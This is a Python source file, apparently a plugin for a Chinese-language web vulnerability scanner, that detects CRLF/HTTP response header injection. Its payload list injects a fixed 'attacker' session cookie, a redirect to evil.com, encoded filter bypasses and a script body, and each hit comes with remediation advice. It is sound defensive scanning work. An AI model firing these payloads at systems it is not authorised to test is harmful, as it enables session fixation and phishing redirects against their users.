"""CRLF 注入检测 POC（HTTP 响应头注入）"""

import urllib.parse
from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH, SEVERITY_MEDIUM


class CRLFInjectionPOC(BasePOC):
    tags = ["crlf", "lfi"]
    name = "CRLF 注入（HTTP 响应头注入）"
    severity = SEVERITY_HIGH
    category = "注入攻击"

    # CRLF 注入 payloads（注入响应头）
    PAYLOADS = [
        # 基础 CRLF
        "\r\nX-Injected: true",
        # 注入 Set-Cookie（会话固定）
        "\r\nSet-Cookie: sessionid=attacker",
        # 注入 Location（开放重定向）
        "\r\nLocation: https://evil.com",
        # 注入多个头
        "\r\nX-Custom: 1\r\nX-Custom2: 2",
        # 绕过过滤（%0d%0a URL 编码）
        "%0d%0aX-Injected:true",
        # 过滤绕过变体
        "\r\nX-Injected:true",
        "\nX-Injected:true",
        # 注入 HTML（配合 XSS）
        "\r\n\r\n<html><script>alert(1)</script>",
    ]

    # 检测响应中是否出现注入的头
    CHECK_HEADERS = [
        "X-Injected", "Set-Cookie", "Location", "X-Custom", "X-Custom2",
    ]

    async def check(self):
        # 先取基线响应头
        base_resp = await self.http.get(self.target.url)
        base_headers = base_resp.get("headers", {}) if base_resp else {}

        parsed = urllib.parse.urlparse(self.target.url)
        params = urllib.parse.parse_qs(parsed.query)

        if not params:
            return await self._check_path_injection(base_headers)

        for param_name in list(params.keys())[:5]:
            original_value = params[param_name][0] if params[param_name] else ""

            for payload in self.PAYLOADS:
                injected_params = params.copy()
                injected_params[param_name] = [f"{original_value}{payload}"]
                query_str = urllib.parse.urlencode(injected_params, doseq=True)
                injected_url = urllib.parse.urlunparse(
                    (parsed.scheme, parsed.netloc, parsed.path,
                     parsed.params, query_str, "")
                )

                resp = await self.http.get(injected_url)
                if not resp:
                    continue

                headers = resp.get("headers", {})

                # 只有注入后新出现的头才算是 CRLF 注入
                for h in self.CHECK_HEADERS:
                    for resp_h, resp_v in headers.items():
                        if h.lower() == resp_h.lower():
                            # 基线中已有该头 → 不是注入产生的
                            if resp_h in base_headers:
                                continue
                            self.logger.add_result(ScanResult(
                                module="漏洞扫描",
                                name=self.name,
                                severity=self.severity,
                                target=injected_url,
                                detail=f"CRLF 注入成功，参数: {param_name}，注入头: {resp_h}",
                                evidence=f"响应头 {resp_h}: {resp_v}\n"
                                         f"Payload: {payload[:80]}",
                                solution="1. 对用户输入的回车换行符(\\r\\n)进行过滤/编码\n"
                                         "2. 使用框架自带的参数编码函数\n"
                                         "3. 设置 HTTP 响应头时禁止包含用户可控的换行符\n"
                                         "4. 启用 CSP 进一步降低 XSS 风险"
                            ))
                            return True

                text = resp.get("text", "")
                if "<script>alert(1)</script>" in text:
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=injected_url,
                        detail=f"CRLF 注入导致响应体污染，参数: {param_name}",
                        evidence=f"响应体包含注入内容\nPayload: {payload[:80]}",
                        solution="过滤用户输入中的 \\r、\\n、%0d、%0a 字符"
                    ))
                    return True
        return None

    async def _check_path_injection(self, base_headers):
        """尝试在 URL 路径中注入 CRLF"""
        base = f"{self.target.base_url}/"
        for payload in self.PAYLOADS[:3]:
            test_url = f"{base}{urllib.parse.quote(payload)}"
            resp = await self.http.get(test_url)
            if not resp:
                continue
            headers = resp.get("headers", {})
            for h in self.CHECK_HEADERS:
                for resp_h in headers:
                    if h.lower() == resp_h.lower():
                        if resp_h in base_headers:
                            continue
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描",
                            name=self.name,
                            severity=self.severity,
                            target=test_url,
                            detail=f"CRLF 注入（路径），注入头: {resp_h}",
                            evidence=f"响应头 {resp_h}: {headers[resp_h]}",
                            solution="过滤 URL 路径中的换行符"
                        ))
                        return True
        return None